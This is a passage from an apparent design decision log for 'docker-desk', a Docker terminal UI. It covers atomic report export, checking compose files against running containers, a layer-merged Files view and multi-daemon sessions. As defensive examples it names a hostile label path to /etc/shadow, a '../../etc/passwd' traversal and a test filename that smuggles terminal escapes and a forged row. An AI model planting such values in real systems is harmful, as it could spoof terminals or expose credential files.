where the file already there may be someone's earlier evidence; choosing another name costs a few
keys. `--force` given at launch applying to the TUI — a flag typed once would then consent to every
later overwrite.

### X10 — The file: 0600, written beside, linked into place

**Decided:** `report.WriteFile` refuses a folder, anything not a regular file or a symbolic link,
an existing file without force (a symbolic link counts as existing: it is not followed), a missing
folder (none is created) and a parent that is a file. It writes to `.docker-desk-export-*.tmp` in
the target's folder (created 0600 by `os.CreateTemp`, `Chmod` 0600 again), syncs, closes, and then
`os.Link`s it to the target — which fails if a file appeared meanwhile — and removes the temporary
name; with force, `os.Rename` replaces atomically. A filesystem without hard links falls back to
`O_CREATE|O_EXCL` on the target, removed again if writing fails. On every error the temporary file
is removed.

**Cost:** a `kill -9` during the write can leave the hidden temporary file (never a partial file
under the chosen name).

### X11 — Paths and the prefilled name

**Decided:** `~` and `~/…` are the home folder (`HOME`, as `os.UserHomeDir`), expanded explicitly
by `report.ExpandPath` — no shell is involved; `~user` is refused rather than guessed; a relative
path is taken from the desk's working folder. The name is
`~/docker-desk-<kind>-<object>-<YYYYMMDD>.<ext>`: the kind is `findings`, `packages` or `space`;
the object is the image as the tab names it (its reference, or short ID when untagged), or for
Space the Docker context's name (`engine` when there is none), reduced to lower-case letters,
digits, dots and dashes; the date is the local date when `w` is pressed.

### X12 — Text: one line per finding, tab-separated

**Decided:** header lines begin with `#` (tool, image, reference, platform, count, each unknown, the
columns); each group is a `## <group>\t<count>` line; each finding one line of eight tab-separated
fields — rule, certainty, source, layer (`L3` or `-`), path, subject, evidence (with
`(value masked)` where it had a value), reason — with `-` for an empty field. Tabs, line breaks,
backslashes and other control characters inside a value are written as escapes, so no value can
start a line or shift a column. Space's text is the totals, then one line per image (size, alone,
together, reason) and per shared group (measure, bytes, layers, images, reason).

### X13 — `--report`: the launch sequence, one request set, one file, an exit code

**Decided:** `--report PATH` with `--report-object` runs the same resolution, transport, ping and
info as the desk, then `collect.FetchImage` (inspect, list, the archive once, the containers using
it) or, for `--report-object :space`, `collect.FetchSpace` (the account and every image's layers),
writes, and exits. `--report-format` defaults to `json`; `cdx` and `txt` are accepted as names.
Exit 0: written, and stdout says where, which format, how many bytes. Exit 1: not written — the
daemon, the image, the analysis or the path — with nothing left at the path. Exit 2: flags that do
not fit (`--report-format`, `--report-object` or `--force` without `--report`; `--report` with
`--check`; a Space export as SPDX or CycloneDX). An existing file or a folder is refused before the
archive is read, so a refusal does not cost the analysis; it is checked again when writing. A
signal cancels the analysis and nothing is written (exit 130). No terminal is needed.

**Why `:space`:** an image reference cannot begin with a colon, so the word cannot shadow an image
called `space`.

### X14 — Space: every figure with its measure, its source and its reason

**Decided:** totals as the daemon states them (or the client library's sums, U1); per image its
size, shared size (null when the daemon did not compute it), containers, whether its layers are
`attributed`, `unattributed` or `not read`, **alone** (the daemon's unique size, exact, or unknown)
and **together** (`space.Index.Frees` of the image and its sharers: exact, at least with "their
unique sizes: …", or unknown with the reason); the shared groups with exact / at least ("2 of its 3
layers have no size…") / unknown; volumes; build-cache records without IDs or times; the notes the
view shows; `stale` when the engine changed after the account was taken (U7). Writable layers are
included only when `m` has measured them, with their own stale flag; `--report` does not measure
them, because only `m` asks the daemon to walk container filesystems (U5). An export while layers
are still being read says so in a note instead of "could not be read".

### X15 — A failed export is a sentence, and the desk goes on

**Decided:** collecting and rendering happen when the operator presses `w` and `Enter` — pure code
over what the view holds, milliseconds. The write itself runs as a command, off the UI's
goroutine; the dialog closes on `y`, the status line says "Writing …", then either
`Exported json to /…/x.json (38576 bytes, mode 0600).` or `Not exported: cannot write /…: <reason>.`
— the reason in the desk's own words (`the folder /srv cannot be written to (permission denied)`),
never a stack of wrapped errors. It is not a job: it changes nothing on the daemon, cannot be
cancelled half-way usefully, and has nothing to show in the Jobs pane that the status line does
not.

### X16 — Left out

Writing anywhere but a local path (no upload, no stdout for the TUI); exporting several images at
once; an export of the Changes or Upstream tabs, or of the Repository browser; a vulnerability
section; SPDX tag-value or CycloneDX XML; signing the files.

## Round fourteen — compose: what the file declares against what runs

The request: a compose project's Details gains a **Declared** tab that checks the claim "these
containers came from that file" — the declared services against the containers, a literal image
against the running one, the file's write time against the newest container's creation, and
compose's recorded config hash as evidence. The plan is the OpenSpec change
`compose-declared-vs-actual` (proposal, design, a spec delta for `compose-projects`, tasks). It
was implemented in one pass with the instruction to decide and record rather than ask; every
choice the plan left open is an entry below.

### Y1 — The file may be read, never run: D15 relaxed

**Decided:** the desk may read the compose file the `config_files` label names, on request, to
compare it with what runs. It never runs the compose tool, never runs `up`, `down`, `build`,
`pull` or `scale`, never interpolates, never writes, and never treats the file as the project's
definition — a project is still its label (D15). Rows are exactly: a declared service no
container carries, a container whose service the file does not declare, an image that differs
when both sides are literals; plus the facts in the header.

| Option | What it gives | Why not |
| --- | --- | --- |
| Keep D15 as it was | nothing to own | the operator's belief that the stack is the file is never checked |
| Fingerprints only (path, existence, mtime, config hash) | no parser | a timestamp and no verdict: it is this screen's header, not a screen |
| **Service set and literal image** | the two mistakes that matter, correct without interpolation | — |
| Full configuration (ports, volumes, env, command, health) | everything | merge order, interpolation and normalisation make most rows "not comparable" |
| `docker compose config --format json` | compose's own merge | runs the tool D15 forbids, needs a binary the desk does not control, interpolates with today's environment |

### Y2 — `go.yaml.in/yaml/v3`: a parser that fails loudly

**Decided:** one module, `go.yaml.in/yaml/v3` v3.0.6, the first runtime dependency the desk has
added for a file format. The document is decoded into a node tree, checked, then into a flat
struct of typed strings — `name`, and per service `image`, `profiles`, and whether `build:`,
`extends:` or a top-level `include:` are present. Any decode error, more than one document, or an
explicit tag refuses the whole file.

**Alternatives:** `gopkg.in/yaml.v3` — the same code frozen at v3.0.1 (2022), the module this
path replaces. A hand-written subset scanner — the house style for SQLite and the SBOM stream
(K1, K2), but those were forced by a request that ruled dependencies out (K2's alternative); YAML's scanner has
to step over block scalars, quoted strings containing colons, flow collections, anchors and merge
keys to reach the fields at all, and a real file (a GitLab one with a 20-line block scalar
holding a flow map, now a test fixture) has every one of them.

**Why:** the choice is not "dependency or none" but "how does it fail". A full parser fails
loudly; a scanner fails plausibly, returning a wrong image from inside a block scalar. Anchors and
`x-` fields are common, and a strict scanner would refuse exactly the files worth comparing.
**Cost:** 1 module in `go.mod`, compiled in, and owned. A `recover` net sits around `Parse`, as in
K2: the mutation sweep and the fuzz test call the unexported `parse` without it, and a planted
fault shows the net catches what `parse` alone does not — so a fault the checks miss is found
rather than caught. An alias bomb is refused by the decoder's own aliasing limit; the 1 MiB cap
bounds everything else.

### Y3 — One read, on request, and never a rendered byte

**Decided:** nothing touches the filesystem — not even a stat — until `Enter` on the tab. The
read is a job: `os.Stat` first, refusing directories, devices, pipes, sockets and files over
1 MiB without opening them; then the file is opened read-only and non-blocking, `fstat`ed again
(a path swapped for a FIFO in between is refused, not waited on), and read through a limit of
1 MiB + 1. The bytes are parsed and dropped.

**The hostile label.** The path comes from container labels, and an image's labels become its
containers' labels: an image can manufacture a project whose config file is `/etc/shadow`. So no
byte of the file is rendered, logged, or put in a job line, except as part of the comparison — a
service name or an image a document of the right shape declares. Parse errors keep only a line
number: the decoder quotes values in its messages (``cannot unmarshal !!str `…` ``), and those
are rewritten. A file that is not a compose document is refused in one sentence; a preview of an
unparseable file was the alternative, and the one place a hostile label could disclose a file.

### Y4 — Local transport only

**Decided:** the comparison runs only when the daemon was reached over a Unix socket. Over SSH or
TCP the tab says the path belongs to the machine that ran compose and reads nothing — not the
remote file (a new class of remote execution), and not a local file at the same path (possibly
another file: a wrong answer is worse than none). Docker Desktop forwards a Unix socket from a
filesystem the desk can read, so the common desktop case is included.

### Y5 — No interpolation: `$` is a refusal, not a value

**Decided:** a declared image containing `$` is a template and is not compared. `.env` is not
read; defaults are not applied, even when, as on the machine this was built on, the default
happens to match. The plan said `${`; bare `$VAR` is compose interpolation too, so the test is a
`$` anywhere (a literal `$` is `$$` in compose, and invalid in a reference either way).

### Y6 — Profiles, one-offs, builds and includes are not drift

**Decided:** a declared service with no container that declares `profiles` is "declared with
profiles; the desk cannot know if they were enabled" — not counted as missing. Containers with
`com.docker.compose.oneoff=True` (left by `docker compose run`) are excluded, both by the plan's
projection and, defensively, by `Compare`. Two cases the plan did not name, decided the same way:
a service that declares `build:` but no `image:`, or inherits through `extends:`, is not compared
(the image it would get is not in front of the desk); a file with a top-level `include:` does not
call a container undeclared, since the included files are not read.

### Y7 — Time is a fact in the header

**Decided:** the file's write time against the newest compared container's creation, as
"written 4s before / 3h after these were created". When the file is later, both times are shown
and the tab says that alone does not make it wrong. No "modified since deploy" verdict: a
checkout, a `touch`, a bind mount or clock skew all move mtime (the same rule as Upstream's
producer timestamps).

### Y8 — Package boundaries

**Decided:** `internal/composefile` holds `Parse`, `Read`/`ReadInfo`, `Merge` and `Compare`, on
plain structs; it imports the standard library, the YAML module and `distribution/reference`
(for normalising a declared image the way Docker does) — nothing of the daemon, the engine or the
UI. `internal/plan` projects the snapshot into `[]composefile.Actual`. `internal/ui` draws the
tab and runs the job. Nothing else imports `composefile`, so removing the tab compiles it out.

### Y9 — `--no-compose-files`, and sandbox fixtures that exist

**Decided:** `--no-compose-files` has `--no-registry`'s shape: it forbids the class, the refusal
names the flag, and `--read-only` does not imply it (the comparison only reads). `fake-dockerd
-compose-dir DIR` writes `shop/compose.yaml` and points the seeded labels into DIR; `blog`'s file
is deliberately absent. Against the seeded containers the shop file holds one of every row: a
moved tag (`web`), a template (`api`), a match (`db`), a service with no container (`cache`), a
profiled service (`debug`), and a container the file does not declare (`worker`). Its write time
is set twenty minutes back, after the containers' creation, so the time fact is shown too.

### Y10 — The comparison is reached from the action menu, but is not an action

**Decided:** "compare with the compose file" is in the Compose action menu, below stop and remove,
with no key of its own; choosing it shows the Declared tab and focuses the Details pane. It lives
in a separate list (`kindViews`), not in `kindActions`.

**Why:** every entry of `kindActions` changes something, and is guarded as such — the safety
tests require each to be marked mutating, to have a key and a safety test, and to be refused in
read-only mode. The comparison is a read and must work read-only. Giving it a key was also
declined: the Compose kind has `t` and `d`, the desk's key space is crowded, and `]` already
reaches the tab.

### Y11 — An explicit tag refuses the whole file

**Decided:** `!reset`, `!override`, `!!str` or any other explicit tag anywhere refuses the file.
The design's risk list said a tagged service would be refused alone; its Y2 and the task list
said the document. The document it is: what a tag means is compose's merge logic, and a tag on
`ports` of one service may change which `image` another file's merge produces.

### Y12 — Before Enter, the write time is "unknown: nothing has been read"

**Decided:** the header shows a "written" line from the start, reading *unknown: nothing has been
read* until `Enter`. The task list put the write time in the header that is drawn before
anything is read; Y3 forbids even a stat before `Enter`. Y3 wins: the line is there, empty,
saying why.

### Y13 — The containers' side is live; the file's is as read

**Decided:** the job keeps the merged declaration (names, images, profiles) and the files' write
times; every frame compares it with the current snapshot. A container stopped, removed or
re-created after the read moves its row at once; the file is read again only on `Enter`. The
header says when it was read. A comparison of up to 32 projects is kept, by project and
config-files label.

### Y14 — The sandbox writes to a fixed directory

**Decided:** `make sandbox` passes `-compose-dir /tmp/docker-desk-sandbox-compose`
(`SANDBOX_COMPOSE`), rewritten on every start, rather than a fresh temporary directory removed on
exit. Removing a directory named by a shell variable was refused by the environment's own safety
check while building this, and a stale file there is harmless: the fake rewrites shop's and moves
a stray blog file aside rather than deleting anything.

### Y15 — Left out

Reading a file over SSH; interpolation in any form; comparing ports, volumes, environment,
command, health checks or replicas; recomputing the config hash; reading `include:`d or
`extends:` files; a "show the file" view; watching the file for changes.

## Round fifteen — the Files view

The request: a full-screen **Files** view, opened with `F` on an image or a container, that shows
what is inside an image — its layers merged into one tree, each path with its type, size, mode and
the layer and build instruction that put it there — and, for a container, the daemon's own list of
what the container added, changed or deleted laid over its image's tree. The plan is the OpenSpec
change `files-explorer` (proposal, design D1–D11, a spec delta for `files-explorer`, tasks). It was
implemented in one pass with the instruction to decide and record rather than ask; every choice the
plan left open is an entry below.

### V1 — A mode on the existing analyser, not a second archive parser

**Decided:** `forensics.Options` gains `Mode`. `ModeFindings` is the **zero value** and is exactly
the analysis as it was, so every caller that predates this round — the Findings tab, `--report`,
the real-daemon checks — is unchanged without being touched. `ModeFiles` reads tar headers only;
`ModeBoth` is the Findings analysis with the listing kept as well.

| Option | What it gives | Why not |
| --- | --- | --- |
| A second parser in `internal/files` | a package with no `forensics` in it | the archive half is the subtle part — legacy and OCI layouts, a nested index, attestation manifests, platform choice, layer order known only from `manifest.json` (which may come last), gzip, zstd, whiteouts, opaque markers, identical layers stored once and linked. A second copy would drift from the first, and the Files view would then disagree with the Findings tab about the same archive |
| Always `ModeFindings`, keep the tree | one mode | reads up to 64 KiB of every file and runs every rule — most of a Findings analysis's cost — for a view that needs none of it, and puts file bodies through the secret scanner for a view that promises not to read them |
| **A mode on the same walk** | one parser, one notion of a layer | — |

### V2 — Headers only, enforced by what is not allocated

**Decided:** in `ModeFiles` the walk records the header and `continue`s before any body is
touched: no `content`, no ELF read, no `dbCapture`, no observations, no path classification, no
fingerprints, and no SBOM scan of JSON blobs (the config is still read, for the history and the
platform). The two buffers file bodies are read into are not even allocated in `ModeFiles`, and a
test asserts it; `finish` returns before any rule and before the package lists, so `Packages` is
`nil` and `Findings` empty. The tar reader skips each body itself.

### V3 — One entry per header, per layer, in the manifest's order

**Decided:** `Report.Files` is a `FileListing`: per manifest layer, every header as a
`FileEntry` — the absolute path cleaned as the walk already cleans layer names (`path.Clean("/"+
name)`, so nothing can name a place above the root), the tar type flag, mode, size (regular
files only), uid, gid, mtime and link target — plus the layer's whiteouts and opaque directories,
its instruction and why it was not read, if it was not. A symlink's target is kept as recorded and
never resolved; a hard link's is cleaned to an absolute path, since it names another entry of the
same tree. The merge into one filesystem is not done here (V7): this package says what each layer
holds, not what the result is. `Report.Files` is tagged `json:"-"` and the report's own collected
document does not carry it, so the Findings cache and `--report` stay the size they were (D5).

### V4 — Three bounds, counted after they are hit; markers count as entries

**Decided:** 200,000 entries, 4,096 bytes of one path (a path of 4,096 is kept, 4,097 is dropped),
48 MiB of path text, checked in that order — length first, so a hostile path is named as what it
is rather than as the entry bound. Every header is counted in `Seen` whatever happens to it, and
each bound has its own dropped count, so the header can say "200,000 of 812,431" and why. A link
target counts toward the length and text bounds like a path. Whiteouts and opaque markers are tar
headers and count toward the bounds too: a dropped marker means a path the image deleted may be
shown, which is what "the index was cut" already warns of. The three fields default when left
zero, so a caller that builds its own `Limits` for other bounds keeps these.

**Alternative rejected:** markers outside the bounds. They would make the bound leak (a layer of a
million whiteouts is as hostile as a million files) for a correctness gain the cut warning already
states.

### V5 — The instruction map, by 1-based layer, and "unknown" as a word

**Decided:** the `instr` slice the rules already build is kept on the report as `Instructions`,
and `Report.Instruction(layer)` reads it by 1-based layer number — the numbering the Packages view
and every finding use. It says `unknown` for an empty history entry, for a history whose
layer-making entries do not match the layers in number (the existing rule: only an exact count
maps), and for a layer number out of range. It is never a guess from a neighbouring entry.

### V6 — A layer the desk cannot decode is named, and holds nothing

**Decided:** a gzip or zstd layer that does not decompress, a zstd layer whose window is above the
desk's bound, a damaged tar, or a layer the manifest lists and the archive lacks, yields `Unread`
with the reason in the desk's own words,
and the other layers are listed in full. What a damaged layer yielded before it broke is kept; the
reason still marks it unread, so the tree is incomplete either way. The view names the layers
(V11) and never claims a path is absent on their account.

**Revised in round thirty-one (ZS1):** a zstd layer that decodes is no longer in this list. When
this was written, carrying a zstd decoder was the alternative rejected — it is the one
compression the desk meets that the standard library does not decode, and a dependency for it
was to be its own decision. That decision has now been taken: the layer is read and merged like
any other, and only a layer that really cannot be decoded is named here.

### V7 — The merge order is the storage driver's, layer by layer

**Decided:** `files.Merge` takes the layers lowest first. Within one layer, its opaque markers and
whiteouts apply first — to the layers below it — and its own entries are then added, because a
layer's markers never hide what that same layer writes (overlayfs and the image spec agree on
this). A later entry at a path replaces the earlier one and becomes its writer; the same
directory written again keeps its contents and takes the new mode; a file replaced by a directory,
or a directory by a file, drops what was there. A tar may name a file before its directory, or
never name the directory at all: such a directory is made and marked `Implicit`, with no layer.
Hard links are an entry naming another and carry no bytes of their own, so a directory's size is
not counted twice.

| Option | Why not |
| --- | --- |
| Entries first, then the layer's markers | a layer that recreates `/var/cache` opaque and fills it would hide its own files |
| Highest layer first, first writer wins | the same result for files, but an opaque directory then has to know which lower layers it hides — a second pass for nothing |
| **Lowest first, markers before entries** | — |

**Counts:** `Removed` is the whiteouts that hit a path the tree held — a whiteout for a path no
lower layer has is not counted, which is what the header's "removed by later layers" means; and
`Hidden` is the entries beneath a removed or opaque directory that went with it. Neither is drawn
(V11 says how many).

### V8 — Directories: computed size, file count, and no layer

**Decided:** after the merge, every directory's size is the sum of the files beneath it and is
marked `Computed`; `Files` counts the non-directories beneath it. A directory keeps the layer that
last wrote its header, but the view shows none (D3): a layer number on a directory that six
layers wrote would read as an answer it is not.

### V9 — Rows are flattened per frame from the expanded set; the cursor is a path

**Decided:** `Flatten(index, expanded, filter, order)` returns only the rows that are visible, so a
frame costs the rows drawn, and the tree's shape is tested without a terminal. Children are stored
by name; `BySize` sorts a copy (largest first, files by their own size and directories by their
computed size, ties by name). The cursor is the path, not a row number. `View.Find` puts it on its
own row, or — while its directory is collapsed or the filter hides it — on its nearest shown
ancestor, without forgetting it: reopened, it is back on its path, as the Packages view keeps a
package a filter hides. Only moving chooses another path.

### V10 — The filter: a substring of the whole path, with its ancestors

**Decided:** case-insensitive substring on the full raw path, so `/usr/local/bin/py` and `python3`
both find `/usr/local/bin/python3.12`; every match is drawn with the directories that hold it,
opened whatever was expanded. The view counts the matches and the paths searched — every path the
index holds — and `MayMiss` is set whenever the index is cut or a layer was not read, so "no path
matches" is always said with "of N searched" and, when it applies, "the index is incomplete". No
glob, no regex: a substring cannot be slow on a hostile name, and it is what is typed.

### V11 — Bounds in the header: kept of seen, each bound by name

**Decided:** `Index.Totals(daemonSize).Lines()` is the header's words, built in the pure package so
a test can read them: "200,000 entries indexed of 812,431 seen", one line per bound that dropped
anything and which bound it was (the entry count, the 4,096-byte length bound, the 48 MB of text),
one line per unread layer with its reason, the removed and hidden counts, and the tree's total
beside the daemon's size for the image. When the two differ, the line says they are **different
measurements, not a contradiction**, and why: the daemon counts every layer's bytes, including
what a later layer replaced or removed; the tree counts only the files left at the end. The test
asserts the sentence, not a ratio.

**Measured at the bound:** building an index of 200,000 entries takes 0.4 to 1.2 s on this machine
(four runs) and holds 55 MB every time (`files.TestTotalsAtTheEntryBound` logs both). That is twice the design's estimate of
~25 MB: each node keeps its mtime, owner, link target and the overlay's fields beside its path.
It is bounded, and the view's cache holds at most two (V17), so the worst case is about 110 MB.
Packing the node was left for when it is shown to matter.

### V12 — Escaping: one function, reversible, for screen and file

**Decided:** `files.Escape` maps a newline to `\n`, every other C0 control character and `DEL` to
`\xNN`, each byte of invalid UTF-8 to `\xNN`, a C1 control (U+0080–U+009F, which a terminal can
read as CSI) to `\u00NN`, and a backslash to `\\`. Everything else — including real non-ASCII names
and a literal U+FFFD — is kept. The backslash is escaped so the mapping can be undone: without it
a name containing the four characters `\x1b` could not be told from one containing ESC, and no
byte of a name is lost or invented. The screen draws the escaped form and the export writes it
(V20), so they cannot disagree.

| Option | Why not |
| --- | --- |
| `strconv.Quote` | escapes every non-ASCII character too: a German or Japanese file name becomes unreadable |
| Strip control characters | loses bytes; two different names can draw identically |
| `encoding/json`'s own escaping in the export | replaces invalid UTF-8 with U+FFFD — a byte invented, another lost — and the screen and file then disagree |
| **One reversible escape, used by both** | — |

### V13 — The overlay copies the path to a change, never the tree

**Decided:** `files.Apply(index, changes)` returns a new index that shares every unchanged
directory with the image's: only the nodes from the root down to each change are copied, so one
image's tree serves every container made from it, and opening a container's Files does not cost a
second tree. Every change path is cleaned as the archive's names are (`path.Clean("/"+p)`), so
`../../etc/passwd` is `/etc/passwd` and nothing can name a place above the root. A path the index
holds is marked changed, added or deleted and keeps the image's size and layer; an added path the
index does not hold is drawn with no size and cannot be expanded; a changed path it does not hold
is drawn, marked as not in the index, and counted as outside; a deleted path it does not hold is
not drawn and is counted (D6). Changes beneath a path the container added are counted on it and
not drawn, because what an added directory holds is not read (D6's deferred archive round); that
something is beneath it is what says it is a directory, since the change list does not. Each
directory above a change counts the changes beneath it, which the view shows on collapsed rows.
`Apply(nil, …)` is the container's changes alone, for a view opened before its image is read.

### V14 — A container's side is `ContainerDiff`, not `CopyFromContainer`

**Decided:** `engine.ContainerChanges(ctx, id)` is `GET /containers/{id}/changes` through the
client's `ContainerDiff`, returning `[]Change{Path, Kind}` with the API's numbering kept (0
changed, 1 added, 2 deleted — `C`, `A`, `D` in `docker diff`). It is a read: the read-only wrapper
passes it through, `TestReadOnlyCoversEveryMutation` lists it among the reads, and the guard on the
real-daemon checks allows it as a `GET`. The fake serves a seeded list per container
(`SetChanges`), an empty list for a container that wrote nothing, and 404 for an unknown one;
`make crosscheck` drives it with the real `docker diff` and compares the output line for line.

**Cost, in bytes:** the change list is a few dozen bytes a path — the sandbox's `shop-web-1`,
with all four cases and its parents, is 15 entries and **522 bytes** of JSON. Reading the
container's own archive (`GET /containers/{id}/archive?path=/`, `CopyFromContainer`) streams its
whole filesystem: the image's bytes again plus the writable layer — for that same container, the
daemon's **187.7 MB** for `nginx:1.27` — to learn sizes the image's index already has, for every
path but the few the container wrote. That is five to six orders of magnitude for the same answer,
and on a remote daemon every byte crosses the network.

**Deferred:** reading a container's own archive is its own later change ("the container archive
round"), with its own pre-flight (the size shown before `Enter`, as V16 does for an image), so that
an added directory's contents and a changed file's new size can be shown. Until then the view says
an added directory's contents are not read and a changed file's size is the image's (V18).

**Relaxed (W1–W7, round eighteen):** `CopyFromContainer` now exists, but only for a copy the
operator asks for, of one path, streamed to the destination named. The tree still reads only the
change list; the sizes this entry deferred are still not shown.

### V15 — `F` from any pane; the view is a read, and closes onto the desk as it was

**Decided:** `F` opens the view when the highlighted kind is Images or Containers, from any pane,
as `S` and `B` do — and in read-only mode, since it reads only. On a volume, a network or a
project it is one status sentence and no view. Inside, the view owns every key (the Packages
idiom); `Esc` clears a filter first and then closes, and `F` closes too. Closing restores focus,
kind and highlight exactly, as Space does. The view keeps its expanded directories, cursor and
filter while it is on the same object, and starts from the top on another; the order is the
operator's and is kept.

**Opening sends nothing on an image.** The facts — reference, short ID, platform, layer count, the
daemon's size — come from the image list and the Details pane's inspect, which is already loaded;
if `F` is pressed before that inspect lands, the view adopts it when it does. On a container,
opening sends exactly one request, the change list (V14). The image's platform is not inspected
for it: `SaveImage` with no platform lets the daemon pick its default, and the archive's own config
then says which platform was read.

### V16 — One job, cancellable, and no partial index

**Decided:** `Enter`, while the image has no index, starts the job **"read the image archive"**:
`SaveImage`, then `forensics.Analyse` in `ModeFiles`, then `files.Build` — the merge runs on the
job's goroutine, not the UI's, since it takes up to a second at the bound (V11). Its status carries
bytes read, layers and entries seen, its log counts and the layout, never a path. `c` cancels it,
and **closing the view cancels it too**: the operator who leaves is not waiting for it, and a
multi-gigabyte read should not go on unseen. A cancelled, failed or broken read keeps nothing and
the header says why ("Cancelled: the stream was closed and nothing was kept"); `Enter` tries again.
There is no size pre-flight beyond the daemon's figure in the opening facts: `Enter` *is* the
consent, which is what the Findings tab's remote-size question asks for.

### V17 — Two indexes, keyed by image ID, owned by the view

**Decided:** the view keeps the last two images' indexes, least recently used dropped, keyed by
image ID (D5). The Findings report cache is not used and not touched: it holds no tree (V3), and a
Files read of an image the Findings tab analysed is a second, visible job — not a hidden cost. A
container's view finds its image's index there, so reading `nginx:1.27` once serves every
container made from it, and the overlay is rebuilt only when the index or the change list changes.

### V18 — A container's states, and what each says

**Decided:** the header says, in this order, the container, its change list ("15 listed by the
daemon, read 12s ago · r reads them again", the age moving each second), what the overlay did
("3 added · 10 changed · 1 deleted; sizes and layers are the image's"), what it could not draw
(changes beneath an added directory; changed paths outside the index; deleted paths the index does
not hold — with "the index is incomplete, which may be why" when it is), and then the image's own
facts and totals. Four states are distinct: the changes alone, before the image is read (no sizes,
and "Enter reads its archive"); the overlay; "This container has written nothing since its image"
(said only once the image's tree is shown — before it, "The daemon lists no changes"); and a change
list that could not be read ("not read: … — r tries again"). `r` reads the change list only; the
image's archive never changes, so its tree is never re-read and carries no age (D7).

A change list of at most 64 entries opens every directory that has a change beneath it, so the
changes are on screen without hunting; a longer one stays closed and each collapsed row says how
many changes are below it. In the detail, an added directory says how many changes the daemon
lists beneath it and that its contents are not read; a changed file's size says it is the image's.
A row beneath a deleted directory is marked as deleted with it.

### V19 — Drawing: the Packages idiom, cut on the left, and a header that can be read

**Decided:** name, size, type and layer columns (and the change, on a container); directories show
`+`/`-` and a trailing `/`, symlinks and hard links `-> target`, all escaped (V12). The name column
is cut on the **left**, so the end of a deep name stays visible. The header scrolls with the rows
but the view opens held at its first line — `k` or `g` at the first row return there, and the first
`↓` only brings the highlighted row into view — so a container's header, taller than the list at
80×24, can be read; a kept filter brings its matches into view at once. A directory's type cell
carries the count of files it holds (`dir 12`, `dir 200k`), beside its computed size, so an opened
directory's entries each show their count and size as the spec asks, without a fifth column at
80. A file whose layer has an unread layer above it is drawn `L3?` (the Packages view's mark for
an unsure layer), and the detail names each such layer and its reason: it may have replaced or
removed the path. The export keeps the layer number and lists the unread layers once. A deleted row is struck
through and dimmed where the terminal has colour, and says `deleted` in its own column everywhere,
so it reads the same without colour (T5). An implied directory (no tar entry of its own) says so in
the detail instead of showing a mode of `0000` it never had.

### V20 — Export: the evidence dialog, text first, names escaped once

**Decided:** `w` collects a `report.Files` document through `collect.Files`, which escapes every
name — paths, link targets, the container's name, and the platform, which comes from the image's
own config and is as untrusted — with `files.Escape`, the function the screen draws with. The
`report` package stays free of desk imports, as its doc requires: it gets escaped strings. JSON
and text are offered, text first (one path per line, tab-separated: the escape leaves no tab or
newline in a name, so a row cannot be forged); SPDX and CycloneDX are refused, as for Space. CSV is
not offered (D8). JSON stores the escaped string, so `encoding/json` never replaces a byte with
U+FFFD. A path the container added has `"size": null`; directories carry no layer. Before the
archive is read there is no index, and `w` writes nothing and says so — on a container too, though
its change list is known: the export is of an index, and a list of changes alone would read as
one. The prefilled name is `docker-desk-files-<object>-<date>.txt`.

### V21 — The sandbox: `nginx:1.27` and `shop-web-1`

**Decided:** the demo's `nginx:1.27`, already the image of `shop-web-1`, gets an archive in the
classic layout (`python:3.12-slim` and `shop/api:dev` are OCI, so both layouts are in the sandbox)
whose three layers match the fake's inspect: a deep tree, a file a later layer replaces, a whiteout
and an opaque directory in one `RUN`, a symlink, a hard link, a character device, a FIFO, a
traversal-shaped name and the hostile name `\x1b[31mred\nforged-row\xff.html`. `shop-web-1`'s
change list has a file changed, a file added, a file deleted and a directory added with an entry
beneath it, each with its parents' `C`, in the order `docker diff` prints. The fixture is new
(`fixture.DemoFiles`) rather than an edit of `DemoPackages`, whose files the packages goldens pin.
`python:3.12-slim` already holds the deep path the end-to-end session filters for.

### V22 — Left out

Reading a container's own archive; a file's contents, a preview or a hash of one; any file-level
difference between a container and its image beyond the daemon's list; globs or regular
expressions in the filter; a size pre-flight dialog before `Enter`; sharing the index with the
Findings report; packing the index node (V11).

**Relaxed (round eighteen):** a container's archive is now read — for a copy out (`o`), of the one
path asked for, never for the tree. Everything else here is still left out.

## Round sixteen — several daemons in one session

The request: let one session hold several daemons — the launch one, and any added from a picker of
this machine's Docker contexts while the desk is open — with one focused at a time and the others
kept under watch; read-only for the whole session; jobs tied to their daemon; removal of any
member, refused while its jobs run; an empty state when none is left. The plan is the OpenSpec
change [`multi-daemon-session`](../openspec/changes/multi-daemon-session/) (proposal, design
D1–D9, spec deltas for `daemon-session`, `daemon-connection`, `engine-events`, `background-jobs`,
`live-stream-responsiveness` and `workspace-layout`, tasks). It was implemented in one pass with
the instruction to decide and record rather than ask; every choice the plan left open is an entry
below, from M10.

### M1 — A session of members; the focused member's engine is what the panes see (design D1)

**Decided:** a new package, `internal/session`, owns an ordered list of members. Each holds its
endpoint, its engine, its hub and, for `ssh://`, its tunnel. `ui.Model` keeps `eng` and `hub` as
the focused member's, and replaces them on a focus change; the call sites that read `m.eng` are
unchanged, and so are the tests that build a desk on one engine — they build a session of one.

**Alternative:** carry a daemon identifier through every call and every job. **Why not:** it
touches every call site and test for a rule that matters only when focus moves.

**Supersedes:** B20's and R7's premise that a session has exactly one daemon (see both).

### M2 — Background members run an events-only hub (design D2)

**Decided:** `live.Hub` has two modes. `ModeFull` is the focused member's: events, ping,
statistics, logs. `ModeEventsOnly` is every other member's: switching to it closes every
statistics and log stream at once, and while in it `SyncStats` and `SetLogTarget` open nothing.
Each member keeps its own event ring, so focusing one shows what it recorded while it was not.

**Alternative:** one shared ring with a daemon column. **Why not:** it is the merged view the
proposal rules out, and a busy daemon would push a quiet one's history out.

### M3 — Nothing of one daemon is shown as another's (design D3)

**Decided:** everything in `ui.Model` that describes the focused daemon — the lists, rows,
highlight, selection, details, every tab's state, the full-screen views, the held Events
snapshot, any open dialog except the picker — is rebuilt from nothing on a focus change
(`switchTo`). What belongs to the operator survives: the pane, the kind, each kind's tab and
filter text, the theme, the jobs, the status line. The new daemon's lists are requested at once,
and the panes say `Loading…` until they answer.

**Cost:** the first frame after a focus change is one listing round trip slower; over ssh that is
a visible pause, and the loading state covers it.

### M4 — Jobs record their daemon; removal and job start take one lock (design D4)

**Decided:** `jobs.Job` has a `Daemon` field — the endpoint as the operator named it — and
`Manager.StartOn` records it. `Manager.CloseDaemon` is the job side of a removal: under the lock
`StartOn` takes, it either returns the jobs running on that daemon (and the removal is refused,
naming them) or marks the daemon closing, after which `StartOn` will not run anything there. The
manager stays process-wide: Cancel and the Jobs pane are unchanged apart from the label.

**Proof:** `jobs.TestStartAndRemoveRaceHasOneWinner` (500 rounds) and
